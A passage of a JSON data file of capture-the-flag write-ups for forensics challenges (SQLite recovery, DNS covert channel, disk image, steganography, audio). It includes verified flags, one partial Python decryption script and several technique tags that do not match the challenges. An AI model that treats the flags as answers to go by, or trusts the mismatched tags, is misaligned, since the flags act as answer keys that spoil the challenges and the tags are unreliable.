    "markdown": "# Boston Ash Archive\n\n- **Team:** NotSoSad\n- **Category:** Forensics\n- **Points:** 150\n- **Difficulty:** Medium\n- **Techniques:** RSA, Reed-Solomon / ECC, SQLite Forensics, SQLi / Web\n\n## Challenge Description\n> Approach-First Nested SQLite & Cryptographic Forensics: GF(256) Reed-Solomon Recovery, XOR-Delta Journal Reconstruction, RBL7 Linking & 20-Stage Chained PLR4 Solving\n\n## Artifact / Resource Link\n- **Repository Folder:** [artifacts/Forensics/boston-ash-archive/](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Forensics/boston-ash-archive)\n- **Key Artifacts:** `Boston_Ash_Archive.sqlite`\n\n## Challenge Overview & Key Insight\nBoston Ash Archive models a burned FEDRA administrative wing archive containing damaged sector fragments, competing revisions, and references to missing records inside Boston_Ash_Archive.sqlite (675,840 bytes). An approach-first forensic workflow preserves the original SQLite artifact in read-only mode while peeling back four encapsulation layers: (1) three nested SQLite volumes recovered sequentially via GF(256)...\n\n**Recon & Observations:** 3.1 Read-Only Triage & Three Nested SQLite Volumes Forensic hygiene begins by opening Boston_Ash_Archive.sqlite strictly in read-only mode (or working on verified copies) so original timestamps, WAL/journal artifacts, and carved fragments remain untouched.\n\n## Step-by-Step Approach / Exploit / Math\nFigure 5.1 — Reconstructed Pipeline (Not a Live Capture): Nested SQLite Volumes, sealed_evidence & 20-Stage PLR4 Chain. Figure 5.2 — User-Provided Verification Screenshot showing the confirmed flag.\n\n1. Executive Summary: Boston Ash Archive models a burned FEDRA administrative wing archive containing damaged sector fragments, competing revisions, and references to missing records inside Boston_Ash_A\n2. Step-by-Step Reconstruction Workflow: 3.1 Read-Only Triage & Three Nested SQLite Volumes\n3. Visual Evidence & Reconstructed Pipeline: Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): Nested SQLite Volumes, sealed_evidence & 20-Stage PLR4 Chain.\n4. Remediation & Lessons Learned: Read-Only Evidence Handling: Always inspect archives and SQLite databases in read-only mode (or hash-verified working copies) so carved fragments, unallocated pages,...\n\n## Verified Flag\n```text\nBYPASS_CTF{c1nd3r5_c4nn07_8ury_7ru7h}\n```\n\n## Takeaway\nRead-Only Evidence Handling: Always inspect archives and SQLite databases in read-only mode (or hash-verified working copies) so carved fragments, unallocated pages, and journal deltas are never overwritten.\n",
    "artifactUrl": "https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Forensics/boston-ash-archive",
    "artifactLabel": "artifacts/Forensics/boston-ash-archive/",
    "artifactFiles": [
      "Boston_Ash_Archive.sqlite"
    ]
  },
  {
    "id": "forensics-crosstalk",
    "slug": "crosstalk",
    "title": "Crosstalk",
    "category": "Forensics",
    "points": 200,
    "difficulty": "hard",
    "flag": "BYPASS_CTF{dns_txid_br34dcrumb_n0_s1gn4tur3_cr0ss_4rt1f4ct}",
    "techniques": [
      "RANSAC",
      "PCAP / Network",
      "Heap / ROP Pwn"
    ],
    "summary": "Approach-First Network & Crypto Forensics: DNS Transaction ID Covert Channel, Wire-Level Variance Audit & SHA-256 Counter-Mode Keystream Recovery",
    "objective": "Crosstalk pairs two unmodified forensic artifacts: a 2,072-byte network packet capture (capture.pcap) containing 16 outbound DNS queries and a 512-byte encrypted payload blob (dump.bin). Applying an approach-first workflow—starting with a byte-exact wire audit across all 16 frames—exposes a hex-encoded decoy DNS query name (not_the_real_channel.example.com) and isolates only five varying packet offsets.",
    "triage": "Both source files were inspected in read-only mode on disk and re-hashed after decryption to guarantee zero mutation: 3. PCAP Wire Audit & Covert Key Extraction (capture.pcap) A full wire audit of capture.pcap confirms 16 identical-length 112-byte UDP/DNS A-query packets (total 24 B global header + 16 × (16 B packet header + 112 B frame) = 2,072 B, 0 trailing bytes).",
    "approach": "Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): PCAP Wire Audit, TXID Key Extraction, and SHA-256 CTR Decryption. Figure 5.2 — User-Provided Verification Screenshot displaying the recovered flag.",
    "keySteps": [
      "Executive Summary: Crosstalk pairs two unmodified forensic artifacts: a 2,072-byte network packet capture (capture.pcap) containing 16 outbound DNS queries and a 512-byte encrypted payload blob (dump",
      "Artifact & Hash Ledger: Both source files were inspected in read-only mode on disk and re-hashed after decryption to guarantee zero mutation:",
      "Visual Evidence & Reconstructed Pipeline: Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): PCAP Wire Audit, TXID Key Extraction, and SHA-256 CTR Decryption.",
      "Lessons Learned & Hardening: DNS TXID Covert-Channel Detection: Diffing every byte across uniform network frames quickly isolates covert protocol-header channels such as DNS Transaction IDs even..."
    ],
    "codeSnippet": "",
    "takeaway": "DNS TXID Covert-Channel Detection: Diffing every byte across uniform network frames quickly isolates covert protocol-header channels such as DNS Transaction IDs even when query names carry explicit decoys.",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Forensics inputs"
      },
      {
        "label": "RANSAC",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "PCAP / Network",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify Crosstalk"
      }
    ],
    "markdown": "# Crosstalk\n\n- **Team:** NotSoSad\n- **Category:** Forensics\n- **Points:** 200\n- **Difficulty:** Hard\n- **Techniques:** RANSAC, PCAP / Network, Heap / ROP Pwn\n\n## Challenge Description\n> Approach-First Network & Crypto Forensics: DNS Transaction ID Covert Channel, Wire-Level Variance Audit & SHA-256 Counter-Mode Keystream Recovery\n\n## Artifact / Resource Link\n- **Status:** `Remote / Reference Only (No local binary)`\n\n## Challenge Overview & Key Insight\nCrosstalk pairs two unmodified forensic artifacts: a 2,072-byte network packet capture (capture.pcap) containing 16 outbound DNS queries and a 512-byte encrypted payload blob (dump.bin). Applying an approach-first workflow—starting with a byte-exact wire audit across all 16 frames—exposes a hex-encoded decoy DNS query name (not_the_real_channel.example.com) and isolates only five varying packet offsets.\n\n**Recon & Observations:** Both source files were inspected in read-only mode on disk and re-hashed after decryption to guarantee zero mutation: 3. PCAP Wire Audit & Covert Key Extraction (capture.pcap) A full wire audit of capture.pcap confirms 16 identical-length 112-byte UDP/DNS A-query packets (total 24 B global header + 16 × (16 B packet header + 112 B frame) = 2,072 B, 0 trailing bytes).\n\n## Step-by-Step Approach / Exploit / Math\nFigure 5.1 — Reconstructed Pipeline (Not a Live Capture): PCAP Wire Audit, TXID Key Extraction, and SHA-256 CTR Decryption. Figure 5.2 — User-Provided Verification Screenshot displaying the recovered flag.\n\n1. Executive Summary: Crosstalk pairs two unmodified forensic artifacts: a 2,072-byte network packet capture (capture.pcap) containing 16 outbound DNS queries and a 512-byte encrypted payload blob (dump\n2. Artifact & Hash Ledger: Both source files were inspected in read-only mode on disk and re-hashed after decryption to guarantee zero mutation:\n3. Visual Evidence & Reconstructed Pipeline: Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): PCAP Wire Audit, TXID Key Extraction, and SHA-256 CTR Decryption.\n4. Lessons Learned & Hardening: DNS TXID Covert-Channel Detection: Diffing every byte across uniform network frames quickly isolates covert protocol-header channels such as DNS Transaction IDs even...\n\n## Verified Flag\n```text\nBYPASS_CTF{dns_txid_br34dcrumb_n0_s1gn4tur3_cr0ss_4rt1f4ct}\n```\n\n## Takeaway\nDNS TXID Covert-Channel Detection: Diffing every byte across uniform network frames quickly isolates covert protocol-header channels such as DNS Transaction IDs even when query names carry explicit decoys.\n"
  },
  {
    "id": "forensics-fedra-blackout-logs",
    "slug": "fedra-blackout-logs",
    "title": "FEDRA Blackout Logs",
    "category": "Forensics",
    "points": 150,
    "difficulty": "hard",
    "flag": "BYPASS_CTF{7h3_c17y_n3v3r_w0k3}",
    "techniques": [
      "RSA",
      "RANSAC",
      "ELF / Binary RE",
      "Heap / ROP Pwn"
    ],
    "summary": "When Boston’s quarantine zone lost power, FEDRA personnel abandoned a storage device containing their final operational records. Parts of the device are unreadable, while other s",
    "objective": "When Boston’s quarantine zone lost power, FEDRA personnel abandoned a storage device containing their final operational records. Parts of the device are unreadable, while other sections contain overlapping copies of the same information. A surviving record of the last completed operation may still exist among the damaged blocks. The challenge is to piece together what the personnel intended to preserve.",
    "triage": "Analyzed provided Forensics artifacts.",
    "approach": "#### Challenge Overview `FEDRA_Blackout_Logs.img` is a three-layer forensic container: 1. `BLKCAP7` outer disk image: 1,383 CRC32-protected `BSEC` records with bit-permuted/XOR-masked 16-bit sector tags, a 3-level JSON metadata tree (`kind 5` → `kind 4` → `kind 3`), and 205 RAID-5-style XOR-parity extents (`kind 1` data / `kind 2` parity). Reconstructing the extents and zlib-inflating yields a 1,062,912-byte `BLKT2` image. 2.",
    "keySteps": [
      "1. FEDRA Blackout Logs: Points: 150 Author: `jasuskixd`",
      "Challenge Description: > When Boston’s quarantine zone lost power, FEDRA personnel abandoned a storage device containing their final operational records. Parts of the device are unreadable, whi",
      "Solution: #### Challenge Overview `FEDRA_Blackout_Logs.img` is a three-layer forensic container: 1. `BLKCAP7` outer disk image: 1,383 CRC32-protected `BSEC` records with bit-permut",
      "C. Missing Information: - Official challenge category: Not included in the original prompt text; categorized here as Forensics / Misc (Algorithmic) based on content."
    ],
    "codeSnippet": "import struct, zlib, hashlib, json\nfrom collections import defaultdict\n\nARCHIVE_PATH = \"/home/gulshan-yadav/.gemini/antigravity/brain/4b939c26-164a-4afe-875f-45e7d89d202d/scratch/archive.bin\"\nDISPATCH = \"DISPATCH-6B135D94C2FF86ABE173F6AAD456048318C448D4A7F0D180\"\n\ndef load_parts():\n    data = open(ARCHIVE_PATH, \"rb\").read()\n    parts = defaultdict(dict)\n    for i in range(len(data)//512):\n        sec = data[i*512:(i+1)*512]\n        if sec[:4] != b\"PLX4\":\n            continue\n        seq, part, total, sz = struct.unpack(\">HHHH\", sec[4:12])\n        payload = sec[12:12+sz]\n        stored_crc, = struct.unpack(\">I\", sec[12+sz:16+sz])\n        if (zlib.crc32(sec[:12+sz]) & 0xffffffff) != stored_crc:\n            continue\n        parts[seq][part] = (total, payload)\n    return parts\n\nPARTS = load_parts()\n\ndef decrypt_seq(seq, prev_str):\n    p = PARTS[seq]\n    total = next(iter(p.values()))[0]\n    blob = b\"\".join(p[k][1] for k in range(total))\n    key = hashlib.shake_256(b\"BA\" + struct.pack(\">I\", seq) + prev_str.encode(\"utf-8\")).digest(len(blob))\n    return zlib.decompress(bytes(a ^ b for a, b in zip(blob, key)))\n\ndef unpack_plr4(raw):\n    if not raw.startswith(b\"PLR4\"):\n        return None\n    pos = 4\n    records = []\n    while pos < len(raw):\n# ... (truncated for brevity; see full script in repo)",
    "takeaway": "- Official challenge category: Not included in the original prompt text; categorized here as Forensics / Misc (Algorithmic) based on content.",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Forensics inputs"
      },
      {
        "label": "RSA",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "RANSAC",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify FEDRA Blackout Logs"
      }
    ],
    "markdown": "# FEDRA Blackout Logs\n\n- **Team:** NotSoSad\n- **Category:** Forensics\n- **Points:** 150\n- **Difficulty:** Hard\n- **Techniques:** RSA, RANSAC, ELF / Binary RE, Heap / ROP Pwn\n\n## Challenge Description\n> When Boston’s quarantine zone lost power, FEDRA personnel abandoned a storage device containing their final operational records. Parts of the device are unreadable, while other s\n\n## Artifact / Resource Link\n- **Repository Folder:** [artifacts/Forensics/Fedra blackout logs/](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Forensics/Fedra%20blackout%20logs)\n- **Key Artifacts:** `FEDRA_Blackout_Logs.img`, `dispatch-output.txt`, `inspect_image.py`, `reconstruction-output.txt`, `solver-output.txt`\n\n## Challenge Overview & Key Insight\nWhen Boston’s quarantine zone lost power, FEDRA personnel abandoned a storage device containing their final operational records. Parts of the device are unreadable, while other sections contain overlapping copies of the same information. A surviving record of the last completed operation may still exist among the damaged blocks. The challenge is to piece together what the personnel intended to preserve.\n\n**Recon & Observations:** Analyzed provided Forensics artifacts.\n\n## Step-by-Step Approach / Exploit / Math\n#### Challenge Overview `FEDRA_Blackout_Logs.img` is a three-layer forensic container: 1. `BLKCAP7` outer disk image: 1,383 CRC32-protected `BSEC` records with bit-permuted/XOR-masked 16-bit sector tags, a 3-level JSON metadata tree (`kind 5` → `kind 4` → `kind 3`), and 205 RAID-5-style XOR-parity extents (`kind 1` data / `kind 2` parity). Reconstructing the extents and zlib-inflating yields a 1,062,912-byte `BLKT2` image. 2.\n\n1. 1. FEDRA Blackout Logs: Points: 150 Author: `jasuskixd`\n2. Challenge Description: > When Boston’s quarantine zone lost power, FEDRA personnel abandoned a storage device containing their final operational records. Parts of the device are unreadable, whi\n3. Solution: #### Challenge Overview `FEDRA_Blackout_Logs.img` is a three-layer forensic container: 1. `BLKCAP7` outer disk image: 1,383 CRC32-protected `BSEC` records with bit-permut\n4. C. Missing Information: - Official challenge category: Not included in the original prompt text; categorized here as Forensics / Misc (Algorithmic) based on content.\n\n## Key Commands / Script\n```python\nimport struct, zlib, hashlib, json\nfrom collections import defaultdict\n\nARCHIVE_PATH = \"/home/gulshan-yadav/.gemini/antigravity/brain/4b939c26-164a-4afe-875f-45e7d89d202d/scratch/archive.bin\"\nDISPATCH = \"DISPATCH-6B135D94C2FF86ABE173F6AAD456048318C448D4A7F0D180\"\n\ndef load_parts():\n    data = open(ARCHIVE_PATH, \"rb\").read()\n    parts = defaultdict(dict)\n    for i in range(len(data)//512):\n        sec = data[i*512:(i+1)*512]\n        if sec[:4] != b\"PLX4\":\n            continue\n        seq, part, total, sz = struct.unpack(\">HHHH\", sec[4:12])\n        payload = sec[12:12+sz]\n        stored_crc, = struct.unpack(\">I\", sec[12+sz:16+sz])\n        if (zlib.crc32(sec[:12+sz]) & 0xffffffff) != stored_crc:\n            continue\n        parts[seq][part] = (total, payload)\n    return parts\n\nPARTS = load_parts()\n\ndef decrypt_seq(seq, prev_str):\n    p = PARTS[seq]\n    total = next(iter(p.values()))[0]\n    blob = b\"\".join(p[k][1] for k in range(total))\n    key = hashlib.shake_256(b\"BA\" + struct.pack(\">I\", seq) + prev_str.encode(\"utf-8\")).digest(len(blob))\n    return zlib.decompress(bytes(a ^ b for a, b in zip(blob, key)))\n\ndef unpack_plr4(raw):\n    if not raw.startswith(b\"PLR4\"):\n        return None\n    pos = 4\n    records = []\n    while pos < len(raw):\n# ... (truncated for brevity; see full script in repo)\n```\n\n## Verified Flag\n```text\nBYPASS_CTF{7h3_c17y_n3v3r_w0k3}\n```\n\n## Takeaway\n- Official challenge category: Not included in the original prompt text; categorized here as Forensics / Misc (Algorithmic) based on content.\n",
    "artifactUrl": "https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Forensics/Fedra%20blackout%20logs",
    "artifactLabel": "artifacts/Forensics/Fedra blackout logs/",
    "artifactFiles": [
      "FEDRA_Blackout_Logs.img",
      "dispatch-output.txt",
      "inspect_image.py",
      "reconstruction-output.txt",
      "solver-output.txt"
    ]
  },
  {
    "id": "forensics-firefly-darkroom",
    "slug": "firefly-darkroom",
    "title": "Firefly Darkroom",
    "category": "Forensics",
    "points": 150,
    "difficulty": "hard",
    "flag": "BYPASS_CTF{wh47_7h3_l19h7_l3f7_83h1nd}",
    "techniques": [
      "Lattice / LLL",
      "GF(2) / Linear Algebra",
      "Reed-Solomon / ECC",
      "LSB / Stego"
    ],
    "summary": "Approach-First Image & Cryptographic Forensics: SNTRAIL1 23×23 Panel Alignment, BMF3 Blue-Channel Calibration & 19-Packet SHAKE256 Chain",
    "objective": "Firefly Darkroom presents paired photographic exposures from a hidden Firefly laboratory (Firefly_Darkroom.bmp, 641,826 bytes) that differ in orientation, color channel permutation, cyclic shifts, and subtle ±1 micro-details.",
    "triage": "Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): SNTRAIL1 23×23 Panels, BMF3 Dispatch & 19-Packet SHAKE256 Chain. Figure 5.2 — User-Provided Verification Screenshot showing the confirmed flag.",
    "approach": "Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): SNTRAIL1 23×23 Panels, BMF3 Dispatch & 19-Packet SHAKE256 Chain. Figure 5.2 — User-Provided Verification Screenshot showing the confirmed flag.",
    "keySteps": [
      "Executive Summary: Firefly Darkroom presents paired photographic exposures from a hidden Firefly laboratory (Firefly_Darkroom.bmp, 641,826 bytes) that differ in orientation, color channel permutation",
      "Step-by-Step Technical Walkthrough: 3.1 Triage & Exposure Alignment",
      "Visual Evidence & Reconstructed Pipeline: Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): SNTRAIL1 23×23 Panels, BMF3 Dispatch & 19-Packet SHAKE256 Chain.",
      "Lessons Learned & Forensic Takeaways: Trailer-First Triage: Always check post-header/post-EOI trailers (SNTRAIL1, BMF3) and metadata before running blind pixel-domain LSB scans."
    ],
    "codeSnippet": "",
    "takeaway": "Trailer-First Triage: Always check post-header/post-EOI trailers (SNTRAIL1, BMF3) and metadata before running blind pixel-domain LSB scans.",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Forensics inputs"
      },
      {
        "label": "Lattice / LLL",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "GF(2) / Linear Algebra",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify Firefly Darkroom"
      }
    ],
    "markdown": "# Firefly Darkroom\n\n- **Team:** NotSoSad\n- **Category:** Forensics\n- **Points:** 150\n- **Difficulty:** Hard\n- **Techniques:** Lattice / LLL, GF(2) / Linear Algebra, Reed-Solomon / ECC, LSB / Stego\n\n## Challenge Description\n> Approach-First Image & Cryptographic Forensics: SNTRAIL1 23×23 Panel Alignment, BMF3 Blue-Channel Calibration & 19-Packet SHAKE256 Chain\n\n## Artifact / Resource Link\n- **Repository Folder:** [artifacts/Forensics/firefly-darkroom/](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Forensics/firefly-darkroom)\n- **Key Artifacts:** `Firefly_Darkroom.bmp`\n\n## Challenge Overview & Key Insight\nFirefly Darkroom presents paired photographic exposures from a hidden Firefly laboratory (Firefly_Darkroom.bmp, 641,826 bytes) that differ in orientation, color channel permutation, cyclic shifts, and subtle ±1 micro-details.\n\n**Recon & Observations:** Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): SNTRAIL1 23×23 Panels, BMF3 Dispatch & 19-Packet SHAKE256 Chain. Figure 5.2 — User-Provided Verification Screenshot showing the confirmed flag.\n\n## Step-by-Step Approach / Exploit / Math\nFigure 5.1 — Reconstructed Pipeline (Not a Live Capture): SNTRAIL1 23×23 Panels, BMF3 Dispatch & 19-Packet SHAKE256 Chain. Figure 5.2 — User-Provided Verification Screenshot showing the confirmed flag.\n\n1. Executive Summary: Firefly Darkroom presents paired photographic exposures from a hidden Firefly laboratory (Firefly_Darkroom.bmp, 641,826 bytes) that differ in orientation, color channel permutation\n2. Step-by-Step Technical Walkthrough: 3.1 Triage & Exposure Alignment\n3. Visual Evidence & Reconstructed Pipeline: Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): SNTRAIL1 23×23 Panels, BMF3 Dispatch & 19-Packet SHAKE256 Chain.\n4. Lessons Learned & Forensic Takeaways: Trailer-First Triage: Always check post-header/post-EOI trailers (SNTRAIL1, BMF3) and metadata before running blind pixel-domain LSB scans.\n\n## Verified Flag\n```text\nBYPASS_CTF{wh47_7h3_l19h7_l3f7_83h1nd}\n```\n\n## Takeaway\nTrailer-First Triage: Always check post-header/post-EOI trailers (SNTRAIL1, BMF3) and metadata before running blind pixel-domain LSB scans.\n",
    "artifactUrl": "https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Forensics/firefly-darkroom",
    "artifactLabel": "artifacts/Forensics/firefly-darkroom/",
    "artifactFiles": [
      "Firefly_Darkroom.bmp"
    ]
  },
  {
    "id": "forensics-firefly-radio-silence",
    "slug": "firefly-radio-silence",
    "title": "Firefly Radio Silence",
    "category": "Forensics",
    "points": 150,
    "difficulty": "medium",
    "flag": "BYPASS_CTF{7h3_57471c_l34rn3d_70_51n9}",
    "techniques": [
      "RSA",
      "GF(2) / Linear Algebra",
      "Reed-Solomon / ECC",
      "DSP / Audio"
    ],
    "summary": "Multi-Layer RF/Audio Forensics: Stereo Unmixing, Multi-Modulation Demodulation, Differential DTMF, Hamming(7,4) & 17-Block nARC Chain",
    "objective": "Firefly Radio Silence models a multi-stage covert radio intercept disguised as noisy stereo field recordings. To recover the final flag, an analyst must peel back four distinct encapsulation and signal-processing layers: (1) an outer RIFF/WAV container carrying custom configuration (bCFG) and encrypted payload (bDAT) chunks alongside a 2×2 integer-mixed stereo baseband signal; (2) 16 affine-mapped modulation...",
    "triage": "Initial RIFF/WAV triage separates standard audio chunks (fmt , data) from non-standard four-character-code (FourCC) chunks. On disk in D:\\CTF\\BypassCTF\\Nocturne_Relay (1).wav, RIFF parsing directly confirms the inner-style chunk layout: fmt (16 B), nrly (256 B), data (1,686,780 B), nIDX (497 B), and nARC (6,861,744 B).",
    "approach": "4.1 Stage 1 — 2×2 Integer Stereo Unmixing & 16-Burst Demodulation The outer WAV's stereo channels (L, R) are a linear integer mixture of two independent source signals (S0, S1). Using the 96-frame calibration preamble at the start of data, solving the linear system recovers the exact 2×2 integer unmixing matrix M = [[3, -2], [1, 4]] (determinant 14), allowing clean separation of the carrier and reference/pilot tracks.",
    "keySteps": [
      "Executive Summary & Threat/Puzzle Model: Firefly Radio Silence models a multi-stage covert radio intercept disguised as noisy stereo field recordings.",
      "Artifact Triage & Container/Filesystem Forensics: Initial RIFF/WAV triage separates standard audio chunks (fmt , data) from non-standard four-character-code (FourCC) chunks.",
      "Step-by-Step Technical Walkthrough: 4.1 Stage 1 — 2×2 Integer Stereo Unmixing & 16-Burst Demodulation",
      "Reconstructed Pipeline & Evidence Retention Note: Evidence Retention Note: The raw outer WAV capture (bCFG/bDAT) was not retained on disk after the event, so live spectrogram/terminal screenshots...",
      "Remediation & Defensive Takeaways: RIFF Chunk Whitelisting: Disallow unauthenticated custom RIFF FourCC chunks (bCFG, bDAT, nrly, nIDX, nARC) in production audio pipelines via strict canonical..."
    ],
    "codeSnippet": "",
    "takeaway": "RIFF Chunk Whitelisting: Disallow unauthenticated custom RIFF FourCC chunks (bCFG, bDAT, nrly, nIDX, nARC) in production audio pipelines via strict canonical re-muxing.",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Forensics inputs"
      },
      {
        "label": "RSA",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "GF(2) / Linear Algebra",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify Firefly Radio Silence"
      }
    ],
    "markdown": "# Firefly Radio Silence\n\n- **Team:** NotSoSad\n- **Category:** Forensics\n- **Points:** 150\n- **Difficulty:** Medium\n- **Techniques:** RSA, GF(2) / Linear Algebra, Reed-Solomon / ECC, DSP / Audio\n\n## Challenge Description\n> Multi-Layer RF/Audio Forensics: Stereo Unmixing, Multi-Modulation Demodulation, Differential DTMF, Hamming(7,4) & 17-Block nARC Chain\n\n## Artifact / Resource Link\n- **Repository Folder:** [artifacts/Forensics/firefly-radio-silence/](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Forensics/firefly-radio-silence)\n- **Key Artifacts:** `The_Silence_of_Fireflies.zip`, `Transmission_01.wav`, `Transmission_02.wav`, `Transmission_03.wav`, `f_compare.png`\n\n## Challenge Overview & Key Insight\nFirefly Radio Silence models a multi-stage covert radio intercept disguised as noisy stereo field recordings. To recover the final flag, an analyst must peel back four distinct encapsulation and signal-processing layers: (1) an outer RIFF/WAV container carrying custom configuration (bCFG) and encrypted payload (bDAT) chunks alongside a 2×2 integer-mixed stereo baseband signal; (2) 16 affine-mapped modulation...\n\n**Recon & Observations:** Initial RIFF/WAV triage separates standard audio chunks (fmt , data) from non-standard four-character-code (FourCC) chunks. On disk in D:\\CTF\\BypassCTF\\Nocturne_Relay (1).wav, RIFF parsing directly confirms the inner-style chunk layout: fmt (16 B), nrly (256 B), data (1,686,780 B), nIDX (497 B), and nARC (6,861,744 B).\n\n## Step-by-Step Approach / Exploit / Math\n4.1 Stage 1 — 2×2 Integer Stereo Unmixing & 16-Burst Demodulation The outer WAV's stereo channels (L, R) are a linear integer mixture of two independent source signals (S0, S1). Using the 96-frame calibration preamble at the start of data, solving the linear system recovers the exact 2×2 integer unmixing matrix M = [[3, -2], [1, 4]] (determinant 14), allowing clean separation of the carrier and reference/pilot tracks.\n\n1. Executive Summary & Threat/Puzzle Model: Firefly Radio Silence models a multi-stage covert radio intercept disguised as noisy stereo field recordings.\n2. Artifact Triage & Container/Filesystem Forensics: Initial RIFF/WAV triage separates standard audio chunks (fmt , data) from non-standard four-character-code (FourCC) chunks.\n3. Step-by-Step Technical Walkthrough: 4.1 Stage 1 — 2×2 Integer Stereo Unmixing & 16-Burst Demodulation\n4. Reconstructed Pipeline & Evidence Retention Note: Evidence Retention Note: The raw outer WAV capture (bCFG/bDAT) was not retained on disk after the event, so live spectrogram/terminal screenshots...\n5. Remediation & Defensive Takeaways: RIFF Chunk Whitelisting: Disallow unauthenticated custom RIFF FourCC chunks (bCFG, bDAT, nrly, nIDX, nARC) in production audio pipelines via strict canonical...\n\n## Verified Flag\n```text\nBYPASS_CTF{7h3_57471c_l34rn3d_70_51n9}\n```\n\n## Takeaway\nRIFF Chunk Whitelisting: Disallow unauthenticated custom RIFF FourCC chunks (bCFG, bDAT, nrly, nIDX, nARC) in production audio pipelines via strict canonical re-muxing.\n",
    "artifactUrl": "https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Forensics/firefly-radio-silence",
    "artifactLabel": "artifacts/Forensics/firefly-radio-silence/",
    "artifactFiles": [
      "The_Silence_of_Fireflies.zip",
      "Transmission_01.wav",
      "Transmission_02.wav",
      "Transmission_03.wav",
      "f_compare.png"
    ]
  },
  {
    "id": "forensics-greyhaven-the-last-evacuation",
    "slug": "greyhaven-the-last-evacuation",
    "title": "GreyHaven: The Last Evacuation",
    "category": "Forensics",
    "points": 150,
    "difficulty": "hard",
    "flag": "BYPASS_CTF{RUN-19B7067568_ACK-59B72360AA_AK-6D62D1450D_CL-0B39B69950}",
    "techniques": [
      "RANSAC",
      "PCAP / Network",
      "SQLite Forensics",
      "SQLi / Web"
    ],
    "summary": "Approach-First Multi-Source Digital Forensics: SHA-256 Manifest Triage, Cross-Log Correlation, FAT12 & PCAP Extraction, and 13-Stage Chain-of-Custody Verification",
    "objective": "GreyHaven: The Last Evacuation simulates an emergency evacuation audit spread across 13 heterogeneous forensic collections (CSVs, JSONL logs, RFC-822 emails, SQLite databases, PNG tEXt metadata, a UDP PCAP, a raw FAT12 disk image, binary recovery fragments, and a sealed ZIP register).",
    "triage": "Extracting Greyhaven_The_Last_Evacuation.zip into D:\\CTF\\greyhaven_evidence\\ produces 13 numbered evidence directories (Evidence_01_Incident_and_Dispatch through Evidence_13_Closure_Attestations), README.md, and SHA256SUMS.txt.",
    "approach": "GreyHaven: The Last Evacuation simulates an emergency evacuation audit spread across 13 heterogeneous forensic collections (CSVs, JSONL logs, RFC-822 emails, SQLite databases, PNG tEXt metadata, a UDP PCAP, a raw FAT12 disk image, binary recovery fragments, and a sealed ZIP register).",
    "keySteps": [
      "Approach-First Methodology & Threat Model: GreyHaven: The Last Evacuation simulates an emergency evacuation audit spread across 13 heterogeneous forensic collections (CSVs, JSONL logs, RFC-822...",
      "Archive Triage & SHA256SUMS Verification: Extracting Greyhaven_The_Last_Evacuation.zip into D:\\CTF\\greyhaven_evidence\\ produces 13 numbered evidence directories (Evidence_01_Incident_and_Dispatch...",
      "Step-by-Step 13-Stage Chain-of-Custody Walkthrough: 4.1 Stages 01–03: Dispatch, Access Control & Clock-Calibrated Run",
      "Reproducible Solver Verification: Running solve_greyhaven.py executes the full 13-stage relational pipeline and outputs the verified 4-part flag:",
      "Visual Evidence & Chain-of-Custody Diagram: Figure 6.1 — Reconstructed 13-Stage Chain-of-Custody Diagram (Not a Live Capture)."
    ],
    "codeSnippet": "",
    "takeaway": "Figure 6.1 — Reconstructed 13-Stage Chain-of-Custody Diagram (Not a Live Capture). Figure 6.2 — User-Provided Verification Screenshot showing the confirmed flag.",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Forensics inputs"
      },
      {
        "label": "RANSAC",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "PCAP / Network",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify GreyHaven: The Last Evacuation"
      }
    ],
    "markdown": "# GreyHaven: The Last Evacuation\n\n- **Team:** NotSoSad\n- **Category:** Forensics\n- **Points:** 150\n- **Difficulty:** Hard\n- **Techniques:** RANSAC, PCAP / Network, SQLite Forensics, SQLi / Web\n\n## Challenge Description\n> Approach-First Multi-Source Digital Forensics: SHA-256 Manifest Triage, Cross-Log Correlation, FAT12 & PCAP Extraction, and 13-Stage Chain-of-Custody Verification\n\n## Artifact / Resource Link\n- **Status:** `Remote / Reference Only (No local binary)`\n\n## Challenge Overview & Key Insight\nGreyHaven: The Last Evacuation simulates an emergency evacuation audit spread across 13 heterogeneous forensic collections (CSVs, JSONL logs, RFC-822 emails, SQLite databases, PNG tEXt metadata, a UDP PCAP, a raw FAT12 disk image, binary recovery fragments, and a sealed ZIP register).\n\n**Recon & Observations:** Extracting Greyhaven_The_Last_Evacuation.zip into D:\\CTF\\greyhaven_evidence\\ produces 13 numbered evidence directories (Evidence_01_Incident_and_Dispatch through Evidence_13_Closure_Attestations), README.md, and SHA256SUMS.txt.\n\n## Step-by-Step Approach / Exploit / Math\nGreyHaven: The Last Evacuation simulates an emergency evacuation 